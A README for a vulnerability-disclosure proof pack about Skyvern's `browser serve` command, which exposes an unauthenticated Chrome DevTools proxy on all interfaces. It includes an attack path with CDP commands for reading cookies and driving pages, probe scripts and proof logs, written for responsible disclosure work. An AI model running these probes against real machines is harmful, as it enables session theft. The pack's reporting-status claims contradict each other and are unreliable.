# skyvern-cve — SKY-CDP-01 proof pack

CVE submission pack for a design flaw in
[Skyvern-AI/skyvern](https://github.com/Skyvern-AI/skyvern):
`skyvern browser serve` publishes a Chrome DevTools Protocol (CDP) proxy on
`0.0.0.0:9222` with no authentication unless the user passes `--api-key`, then
prints a `127.0.0.1` URL. A peer on the same network gets full control of the
served Chrome.

Code-verified against `Skyvern-AI/skyvern` @
`8527dea885499bfc6022639c449423349c804cbe` and runtime-verified at module
level: the unmodified `skyvern/cli/core/unified_server.py` was executed and
answered on the machine's LAN address with no credential.

Status: **ready for private vendor disclosure.** The real CLI and a real
Chromium were run with and without `--api-key`; the remaining gap is an
independent second-machine test, which is not a disclosure blocker.

## Quick start

```bash
git clone https://github.com/Teycir/skyvern-cve.git && cd skyvern-cve
./reproduce_all.sh
```

The runner fetches the pinned commit, checks that `HEAD` matches it, builds a
virtualenv, runs eight static checks and the module-level runtime proof (real
`unified_server.py` with a stand-in Chrome), and ends with
`ALL POCS PASSED`. It does **not** start the real Skyvern CLI or a real
Chromium — those runs (`evidence/poc_run_real.log`,
`evidence/poc_run_keyed.log`) need a separately started `skyvern browser
serve`; `--host`/`--real` probe a live instance, and the keyed auth control
is run manually as shown under [Auth control with the real CLI](#auth-control-with-the-real-cli).

For a live `skyvern browser serve` on another machine:

```bash
./reproduce_all.sh --host 192.168.1.20
```

## Contents

- [Quick start](#quick-start)
- [Timeline](#timeline)
- [Vulnerabilities found](#vulnerabilities-found)
- [The bug, simply](#the-bug-simply)
- [Attack path](#attack-path)
- [Secondary hypothesis (unverified)](#secondary-hypothesis-unverified)
- [Potential harm](#potential-harm)
- [Affected](#affected)
- [Severity](#severity)
- [What is proven (8527dea source)](#what-is-proven-8527dea-source)
- [Runtime proof](#runtime-proof)
- [What is not proven](#what-is-not-proven)
- [Changes since v1](#changes-since-v1)
- [Repo layout](#repo-layout)
- [Reproduce](#reproduce)
- [Report metadata](#report-metadata)
- [Disclosure status](#disclosure-status)
- [Evidence](#evidence)
- [License](#license)

## Timeline

| UTC | Event | Proof |
|---|---|---|
| 2026-12-12 | Full audit of `8527dea` (23.7k stars). API auth model, WebSocket streams, artifact signing, SSRF guards and CLI servers reviewed; `browser serve` found without a browser guard on the bound interface. | [`evidence/environment.txt`](evidence/environment.txt) |
| 2026-12-12 | Code excerpts captured and report written. | [`evidence/source_snippets.txt`](evidence/source_snippets.txt) · [`cve-submission/report.md`](cve-submission/report.md) |
| 2026-12-12 | Pack v1 built; PoCs added. | tag `v1` |
| 2026-12-13 | Runtime proof: the real module served CDP on the LAN address with no key, and returned 401 when a key was set. | [`evidence/poc_run.log`](evidence/poc_run.log) |
| 2026-12-13 | Review pass. Rebinding demoted to a secondary hypothesis, CWE list narrowed, `--use-local-profile` claim checked in code, commit pinning fixed in the runner. | [Changes since v1](#changes-since-v1) |
| 2026-12-13 | Real `skyvern browser serve` (skyvern 1.0.58, Chromium 158, no `--api-key`): LAN read of `/json/list`, CDP upgrade, test cookie read, page navigation. | [`evidence/poc_run_real.log`](evidence/poc_run_real.log) |
| 2026-12-13 | Auth control on the real CLI: `--api-key` gave 401 without the key and with a wrong key, 200 with the right key, and refused the WebSocket upgrade without it. | [`evidence/poc_run_keyed.log`](evidence/poc_run_keyed.log) |
| 2026-12-13 | V3 review corrections applied (claims trimmed, CVSS 8.3, WS assertions require 401); pack made public. | this commit |
| 2026-12-12 | Private advisory submitted to Skyvern via GitHub API — GHSA `GHSA-6mqg-wvrj-m6jg` (triage). | [`disclosure/contact-log.md`](disclosure/contact-log.md) |
| 2026-12-13 | CVE assignment requested from VulnCheck — submission `b8d308a8-608a-4bd7-b5e8-510924c5e3a2`. | [`disclosure/contact-log.md`](disclosure/contact-log.md) |

## Vulnerabilities found

| ID | Vulnerability | Severity | CVSS 3.1 | Status |
|---|---|---|---|---|
| SKY-CDP-01 | `skyvern browser serve`: CDP proxy bound to `0.0.0.0:9222`, auth optional, prints `127.0.0.1` | High | 8.3 `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L` | Confirmed in source and reproduced with the real CLI + Chromium; ready for private disclosure, not yet reported |

## The bug, simply

`skyvern browser serve` starts a proxy in front of a Chrome that Skyvern
controls. Behind the proxy is CDP, the protocol that reads cookies and drives
pages.

The proxy listens on every network interface. It asks for an API key only if
the user passed `--api-key`. It then prints `http://127.0.0.1:9222`, so the
user believes only this machine can reach it.

A peer on the same network can open `/json/list` and then `/devtools/...` with
no key. It reads the cookie jar and acts as every signed-in account in that
profile.

## Attack path

```text
victim runs:  skyvern browser serve              (no --api-key, default port 9222)
              -> browser.py:2093  UnifiedServerConfig(api_key=api_key)   # None here
              -> unified_server.py:82  web.TCPSite(runner, "0.0.0.0", 9222)
              -> unified_server.py:42  if self.config.api_key: ...       # skipped
              -> browser.py:2107  prints http://127.0.0.1:9222

attacker on the same LAN:
  GET  http://victim:9222/json/list              -> target list, no auth
  WS   ws://victim:9222/devtools/browser/<id>
  {"id":1,"method":"Storage.getCookies"}         -> cookie jar
  {"id":2,"method":"Page.navigate","params":{"url":"https://mail.example"}}
  {"id":3,"method":"Runtime.evaluate","params":{"expression":"document.title"}}
```

## Secondary hypothesis (unverified)

The proxy also has no `Host` or `Origin` check. In theory a web page could
reach `ws://127.0.0.1:9222/devtools/...` through DNS rebinding and skip the
LAN step.

This is **not** part of the score, the CWE list or the reproduction. It needs
browser cache behaviour, private-network-access rules and a working reply
path, and none of that was tested. `pocs/rebind.html` is a starting point for
that experiment only. The LAN exposure stands on its own.

## Potential harm

- **Confidentiality:** the cookie jar and storage of the served profile, so
  potential session compromise of websites whose authentication material is
  accessible through that browser context.
- **Integrity:** JavaScript execution in the browser context, navigation and
  file downloads to the host through CDP.
- **Exposed users:** anyone who follows the documented quick start on a
  laptop on a shared network, a Docker host with a published port, or a cloud
  VM in a shared VPC.

## Affected

- `skyvern` CLI at `8527dea885499bfc6022639c449423349c804cbe` (2026-12-12)
- Earlier releases that ship `cli/core/unified_server.py` and the
  `browser serve` command; not checked tag by tag
- Any OS: the bind and the middleware are plain aiohttp code

## Severity

- **High 8.3** — `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:L`
- `A:L` rather than `A:H`: full browser control is demonstrated, but loss of
  availability of the Skyvern service itself is not; `Browser.close` ends the
  Chrome session while the CLI and proxy keep running.
- Why `AV:A`: the attacker needs a position on the same network.
- Why `PR:N`: no credential is needed when no key is configured.
- Why `UI:N`: the victim does nothing beyond starting the documented command.
- CWE: **CWE-306** (missing authentication for a critical function),
  **CWE-1327** (binding to an unintended address), **CWE-284** (improper
  access control). CWE-346 and CWE-942 apply only to the unverified rebinding
  hypothesis and are not part of the score.

## What is proven (8527dea source)

- `browser.py:1894` registers `skyvern browser serve`.
- `browser.py:1916-1920` — `--api-key` is `str | None = typer.Option(None, ...)`.
- `browser.py:1980-1981` — only `--tunnel` calls `_require_tunnel_api_key`.
- `browser.py:2093-2098` — the key is passed to
  `UnifiedServerConfig(port=..., chrome_cdp_port=..., api_key=api_key)`, so the
  CLI is what decides whether auth exists.
- `unified_server.py:82` — `web.TCPSite(self._runner, "0.0.0.0", port)`, a
  literal; there is no host option.
- `unified_server.py:42` — the key check runs only `if self.config.api_key:`.
- `unified_server.py:75-86` — `/json`, `/json/version`, `/json/list`,
  `/json/protocol`, `/devtools/{path:.*}`, `/health`.
- `unified_server.py:158-196` — `/devtools/{path:.*}` forwards to
  `ws://127.0.0.1:{chrome_cdp_port}/devtools/{path}` with no filter.
- `browser.py:2107-2108` — prints `http://127.0.0.1:{port}` and
  `ws://127.0.0.1:{port}/devtools/browser/{id}`.
- `docs/browsers.mdx:419` — the warning covers the ngrok tunnel only.

## Runtime proof

The runner executes the real module with `api_key=None` and a stand-in Chrome,
on ephemeral ports:

```bash
./reproduce_all.sh
```

Output ([`evidence/poc_run.log`](evidence/poc_run.log)):

```text
LAN address used as the attacker: 192.168.1.106
started real UnifiedServer on port 33333 with api_key=None
PASS 1: TCP connect to 192.168.1.106:33333 succeeded (socket is not loopback-only)
PASS 2: GET /json/list -> 200 with no x-api-key, 1 target(s)
        attacker gets: ws://192.168.1.106:33333/devtools/page/SKY-CDP-01-PAGE
PASS 3: /devtools WebSocket upgraded and relayed the CDP message, no auth
PASS 4: control — with api_key set, the same request gets 401
RESULT: 0 failure(s)
RUNTIME PROOF: the real module serves CDP on the LAN with no credential
```

The control matters: the same code with `api_key="s3cret"` returns 401 without
the header and 200 with it. The only thing between a peer and CDP is the flag.

### Real CLI and real Chrome

The command was then started for real on this host, with no `--api-key`:

```bash
skyvern browser serve --headless --port 9555 --chrome-path /snap/bin/chromium
# skyvern 1.0.58, Chromium 158.0.8127.88
# ss: LISTEN 0.0.0.0:9555   (proxy)  and  127.0.0.1:10555  (Chrome CDP)
```

`pocs/real_cli_probe.py 192.168.1.106 9555` then acted as a network peer
([`evidence/poc_run_real.log`](evidence/poc_run_real.log)):

```text
PASS 1: GET /json/version -> 200 'Chrome/158.0.8127.88', no x-api-key
PASS 2: GET /json/list -> 200, 2 target(s), no x-api-key
PASS 3: /devtools WebSocket upgraded with no credential
PASS 4: Runtime.evaluate ran in the page (title='before')
PASS 5: Storage.getCookies returned the test cookie (1 cookie(s) in the jar)
PASS 6: Page.navigate changed the page (title='after')
REAL CLI PROOF: a network peer read cookies and drove the served Chrome with no credential
```

Limit: the client runs on the same machine and uses its LAN address. That
proves the proxy is reachable off-loopback and that the served Chrome obeys
CDP, but it is not a second-machine test.

### Auth control with the real CLI

The same command was then started with a key:

```bash
skyvern browser serve --headless --port 9556 --api-key test-secret
.venv/bin/python pocs/keyed_cli_probe.py 192.168.1.106 9556 test-secret
```

[`evidence/poc_run_keyed.log`](evidence/poc_run_keyed.log):

```text
PASS 1: /json/list, no key -> 401
PASS 2: /json/list, wrong key -> 401
PASS 3: /json/list, correct key -> 200
PASS 4: WebSocket, no key -> refused
PASS 5: WebSocket, wrong key -> refused
PASS 6: WebSocket with the key -> 101 and CDP answers (Chrome/158.0.8127.88)
AUTH CONTROL: the real CLI --api-key protects both HTTP and the WebSocket upgrade
```

## What is not proven

- No second physical or virtual machine was used. The probe connects from this
  host to its own LAN address.
- The cookie read used a test cookie from the probe's own page, not a real
  profile cookie or a logged-in site, so extraction of an existing session was
  not shown.
- Whether a copied `Login Data` file can be decrypted on the victim OS was not
  tested.
- DNS rebinding was not tested, and is excluded from the severity.

## Changes since v1

| Change | Why |
|---|---|
| DNS rebinding moved to a secondary, unscored hypothesis | Browser assumptions were untested; LAN access is enough |
| `pocs/rebind.html` keeps the socket open until replies arrive | v1 closed it right after sending |
| CWE narrowed to 306, 1327, 284 | 346 and 942 belong to the rebinding hypothesis |
| `reproduce_all.sh` pins and verifies `8527dea885…` | v1 cloned the default branch, which can move |
| Static check 8 added: CLI passes `api_key` into `UnifiedServerConfig` | Proves the affected command starts the affected server |
| `--use-local-profile` claim reworded | `Login Data` is copied (cache denylist checked); usability of passwords is untested |
| Real CLI + real Chrome run added | The module run alone did not prove the command starts it |
| Auth control moved to the real CLI (`--api-key`) | The module control did not prove the flag protects Chromium |
| Impact reworded to "potential session compromise" | Cookie validity and application protections vary |
| `advisory.json` notes rewritten | They still said no real Chrome was used |
| CVSS `A:H` → `A:L` (8.8 → 8.3) | Browser control is proven; loss of Skyvern service availability is not |
| Cross-tenant (Skyvern Cloud) claim removed | Only the local `browser serve` command was tested |
| Saved-password (`Login Data`) impact removed from the narrative | Password decryption was never demonstrated |
| WebSocket rejection now requires HTTP 401 | "Not 101" could pass on an unrelated error |

## Repo layout

- `README.md` — this file
- `advisory.json` — machine-readable record
- `disclosure/contact-log.md` — contact log (empty until the report is sent)
- `cve-submission/advisory.md` — paste-ready GitHub advisory
- `cve-submission/report.md` — full report
- `cve-submission/attack-path-simple.md` — plain-language narrative
- `pocs/check_source.py` — eight static checks
- `pocs/repro_bind_auth.py` — runs the real module with a stand-in Chrome
- `pocs/requirements.txt` — aiohttp, httpx, structlog
- `pocs/lan_cdp_probe.py` — light live probe: no-auth `/json` read and WS upgrade
- `pocs/real_cli_probe.py` — drives a real `browser serve`: cookie read, navigation
- `pocs/keyed_cli_probe.py` — auth control against `--api-key`: 401s, refusals, 101
- `pocs/rebind.html` — untested rebinding page (secondary)
- `reproduce_all.sh` — pinned fetch, venv, all checks, `ALL POCS PASSED`
- `evidence/source_snippets.txt` — code with line numbers
- `evidence/environment.txt` — commit, host, bind proof
- `evidence/poc_run.log` — runtime proof output
- `evidence/poc_run_real.log` — real CLI + Chromium run
- `evidence/poc_run_keyed.log` — auth control with `--api-key`
- `evidence/SHA256SUMS.txt`, `SHA256SUMS.txt` — integrity manifests

## Reproduce

```bash
./reproduce_all.sh                       # pinned fetch + all checks
./reproduce_all.sh /path/to/skyvern      # existing checkout (must be the pinned commit)
./reproduce_all.sh --refresh             # drop a stale checkout and refetch
./reproduce_all.sh --host 192.168.1.20   # also probe a live serve
./reproduce_all.sh --real 192.168.1.20   # drive a live serve: cookie read + navigation
```

The runner:

1. fetches `8527dea885…` with `git fetch --depth 1 origin <sha>`, not a branch
   head, and aborts unless `git rev-parse HEAD` matches;
2. builds `.venv` and installs `pocs/requirements.txt`;
3. runs the eight static checks and the runtime proof;
4. with `--host`, probes a live `skyvern browser serve`.

## Report metadata

| Field | Value |
|---|---|
| Target | `Skyvern-AI/skyvern`, CLI `browser serve` |
| Commit | `8527dea885499bfc6022639c449423349c804cbe` (2026-12-12) |
| Engagement dir | `~/Repos/skyvern-audit` (clone), `~/Repos/skyvern-cve` (pack) |
| Generated (UTC) | 2026-12-13 |
| Tested binaries | unmodified `unified_server.py` from `8527dea` with a stand-in Chrome; and the real skyvern 1.0.58 CLI with Chromium 158.0.8127.88 |
| Scope | Source read of the serve command and server; one pass over the API auth model, streams, artifact signing, SSRF guards and inbound webhooks |
| Status | Reported to vendor (GHSA triage) and VulnCheck; independent second machine untested |
| Disclosure | Vendor advisory sent 2026-12-12 (GHSA `GHSA-6mqg-wvrj-m6jg`, triage); VulnCheck CVE request sent 2026-12-13 (`b8d308a8-608a-4bd7-b5e8-510924c5e3a2`) |

## Disclosure status

Reported to the vendor on 2026-12-12 via GitHub private vulnerability
reporting — GHSA `GHSA-6mqg-wvrj-m6jg` (state `triage`), body in
`cve-submission/advisory.md`. CVE assignment was requested from VulnCheck on
2026-12-13 (submission `b8d308a8-608a-4bd7-b5e8-510924c5e3a2`). No public
issue was opened. Novelty is not claimed: exposing a
CDP endpoint is a known class, and this pack claims only that Skyvern's own
proxy publishes it on every interface with auth off by default.

## Evidence

- `evidence/source_snippets.txt` — excerpts with file and line numbers
- `evidence/environment.txt` — commit, host, bind literal, optional-key proof
- `evidence/poc_run.log` — runtime proof output
- `evidence/SHA256SUMS.txt` — manifest for `evidence/`
- `SHA256SUMS.txt` — manifest for the pack

## License

[MIT License](LICENSE) — Copyright (c) 2026 Teycir
